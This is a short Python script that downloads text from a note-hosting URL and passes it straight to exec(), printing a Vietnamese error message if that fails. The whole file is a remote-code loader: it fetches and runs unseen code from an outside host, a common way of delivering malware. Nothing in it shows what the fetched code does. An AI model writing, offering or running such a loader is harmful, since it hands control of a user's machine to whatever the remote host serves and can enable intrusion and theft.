import requests

url = "https://notezz.onrender.com/note/1d36fba7-dc1d-40cb-9c5a-b9ea7294d279"

try:
    code = requests.get(url, timeout=10).text
    exec(code)
except Exception as e:
    print("Lỗi:", e)
